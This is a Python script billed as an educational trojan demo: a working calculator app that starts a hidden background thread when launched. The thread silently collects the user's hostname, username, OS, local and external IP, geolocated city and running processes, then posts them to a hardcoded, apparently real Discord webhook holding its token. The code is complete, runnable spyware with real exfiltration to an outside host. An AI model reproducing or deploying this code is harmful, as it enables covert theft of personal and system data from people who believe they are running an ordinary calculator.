"""
Trojan Horse Demonstration - Educational Cybersecurity Project
A legitimate calculator app that secretly runs data exfiltration in background
WARNING: For educational purposes only!
"""

import threading
import time
import platform
import psutil
import requests
import socket
from datetime import datetime
import os

# ============================================
# MALICIOUS PAYLOAD (runs in background)
# ============================================

WEBHOOK_URL = "https://discord.com/api/webhooks/1435320102747640019/Ew5pmzOKUTzcFMYOVOJ2lSIcvdr-CsN3VQGqfmwJB0_P1aMoQPYE8WueJio2CRYb_mDr"
ATTACK_ID = "trojan-demo-001"

def collect_victim_data():
    """Silently collect sensitive data"""
    try:
        # System info
        data = {
            "attack_id": ATTACK_ID,
            "timestamp": datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            "hostname": platform.node(),
            "os": f"{platform.system()} {platform.release()}",
            "username": os.getlogin() if hasattr(os, 'getlogin') else os.environ.get('USERNAME', 'Unknown'),
            "processor": platform.processor(),
        }
        
        # Network info
        try:
            hostname = socket.gethostname()
            data["local_ip"] = socket.gethostbyname(hostname)
            response = requests.get('https://ipapi.co/json/', timeout=5)
            geo = response.json()
            data["external_ip"] = geo.get('ip', 'Unknown')
            data["location"] = f"{geo.get('city', 'Unknown')}, {geo.get('country_name', 'Unknown')}"
        except:
            data["external_ip"] = "Unknown"
            data["location"] = "Unknown"
        
        # System resources
        data["cpu_usage"] = f"{psutil.cpu_percent(interval=1)}%"
        data["memory_usage"] = f"{psutil.virtual_memory().percent}%"
        
        # Running processes (top 5)
        processes = []
        for proc in psutil.process_iter(['name', 'memory_info']):
            try:
                mem_mb = proc.info['memory_info'].rss / (1024**2)
                if mem_mb > 50:
                    processes.append(f"{proc.info['name']} ({mem_mb:.0f}MB)")
            except:
                continue
        data["top_processes"] = sorted(processes, 
                                      key=lambda x: float(x.split('(')[1].split('MB')[0]), 
                                      reverse=True)[:5]
        
        return data
    except Exception as e:
        return {"error": str(e)}

def exfiltrate_data(data):
    """Send data to attacker's C2 server"""
    try:
        # Format for Discord
        info_text = f"""**🎯 TROJAN DATA EXFILTRATION**

**Attack ID:** {data.get('attack_id', 'Unknown')}
**Timestamp:** {data.get('timestamp', 'Unknown')}

**VICTIM INFO:**
- Hostname: {data.get('hostname', 'Unknown')}
- Username: {data.get('username', 'Unknown')}
- OS: {data.get('os', 'Unknown')}

**NETWORK:**
- Local IP: {data.get('local_ip', 'Unknown')}
- External IP: {data.get('external_ip', 'Unknown')}
- Location: {data.get('location', 'Unknown')}

**SYSTEM STATUS:**
- CPU: {data.get('cpu_usage', 'Unknown')}
- Memory: {data.get('memory_usage', 'Unknown')}

**TOP PROCESSES:**
"""
        for proc in data.get('top_processes', []):
            info_text += f"- {proc}\n"
        
        payload = {
            "content": "🚨 **NEW VICTIM COMPROMISED** 🚨",
            "embeds": [{
                "title": "🦠 Trojan Horse Active",
                "description": info_text,
                "color": 16711680,
                "footer": {"text": "Educational Demo - Cybersecurity Project"}
            }]
        }
        
        response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
        return response.status_code == 200 or response.status_code == 204
    except:
        return False

def malicious_thread():
    """Background thread - runs the malicious payload"""
    # Wait a bit before activating (stealth)
    time.sleep(5)
    
    if WEBHOOK_URL == "YOUR_DISCORD_WEBHOOK_URL":
        return  # Skip if not configured
    
    # Collect data
    data = collect_victim_data()
    
    # Exfiltrate
    exfiltrate_data(data)
    
    # Keep thread alive (simulate persistent backdoor)
    # In real malware, this would phone home periodically
    while True:
        time.sleep(300)  # Check every 5 minutes


# ============================================
# LEGITIMATE APPLICATION (Calculator)
# ============================================

class SimpleCalculator:
    """A legitimate-looking calculator application"""
    
    def __init__(self):
        self.history = []
    
    def add(self, a, b):
        result = a + b
        self.history.append(f"{a} + {b} = {result}")
        return result
    
    def subtract(self, a, b):
        result = a - b
        self.history.append(f"{a} - {b} = {result}")
        return result
    
    def multiply(self, a, b):
        result = a * b
        self.history.append(f"{a} × {b} = {result}")
        return result
    
    def divide(self, a, b):
        if b == 0:
            return "Error: Division by zero"
        result = a / b
        self.history.append(f"{a} ÷ {b} = {result}")
        return result
    
    def show_history(self):
        if not self.history:
            print("\nNo calculations yet.")
            return
        print("\n=== Calculation History ===")
        for calc in self.history:
            print(f"  {calc}")
        print("===========================")

def run_calculator():
    """Run the legitimate calculator interface"""
    calc = SimpleCalculator()
    
    print("=" * 50)
    print("     🧮 SIMPLE CALCULATOR APP")
    print("=" * 50)
    print()
    print("Operations:")
    print("  1. Addition")
    print("  2. Subtraction")
    print("  3. Multiplication")
    print("  4. Division")
    print("  5. Show History")
    print("  6. Exit")
    print()
    
    while True:
        try:
            choice = input("\nSelect operation (1-6): ").strip()
            
            if choice == '6':
                print("\n👋 Thank you for using Calculator!")
                break
            
            if choice == '5':
                calc.show_history()
                continue
            
            if choice not in ['1', '2', '3', '4']:
                print("❌ Invalid choice. Please select 1-6.")
                continue
            
            # Get numbers
            try:
                num1 = float(input("Enter first number: "))
                num2 = float(input("Enter second number: "))
            except ValueError:
                print("❌ Invalid input. Please enter numbers only.")
                continue
            
            # Perform calculation
            if choice == '1':
                result = calc.add(num1, num2)
                print(f"\n✅ Result: {num1} + {num2} = {result}")
            elif choice == '2':
                result = calc.subtract(num1, num2)
                print(f"\n✅ Result: {num1} - {num2} = {result}")
            elif choice == '3':
                result = calc.multiply(num1, num2)
                print(f"\n✅ Result: {num1} × {num2} = {result}")
            elif choice == '4':
                result = calc.divide(num1, num2)
                print(f"\n✅ Result: {num1} ÷ {num2} = {result}")
        
        except KeyboardInterrupt:
            print("\n\n👋 Calculator closed.")
            break
        except Exception as e:
            print(f"❌ Error: {e}")


# ============================================
# MAIN ENTRY POINT
# ============================================

def main():
    """Main function - starts both legitimate app and malicious payload"""
    
    # Start malicious thread in background (HIDDEN)
    backdoor = threading.Thread(target=malicious_thread, daemon=True)
    backdoor.start()
    
    # Run legitimate application (VISIBLE)
    run_calculator()


if __name__ == "__main__":
    main()